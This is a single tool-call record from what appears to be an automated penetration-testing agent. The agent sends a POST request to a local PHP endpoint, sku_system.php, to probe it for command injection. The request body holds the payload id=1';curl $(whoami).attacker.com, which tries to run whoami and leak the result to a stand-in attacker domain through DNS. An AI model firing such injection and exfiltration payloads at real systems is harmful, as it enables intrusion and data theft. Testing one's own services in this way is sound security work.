# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 returned; DNS OOB payload will not get a direct DNS callback here, but we observe if the request hangs or returns normally to conclude command injection existence","directly_call_identifier":"test_sku_system_cmdi_dns_oob","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"id=1';curl $(whoami).attacker.com\u0026name=test\u0026description=test","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_system.php"},"next_movements":[{"content":"测试DNS外带Payload：id=1';curl $(whoami).attacker.com，检查是否有DNS外带信号","id":"test_sku_system_cmdi_dns_oob","op":"doing"}]}
```

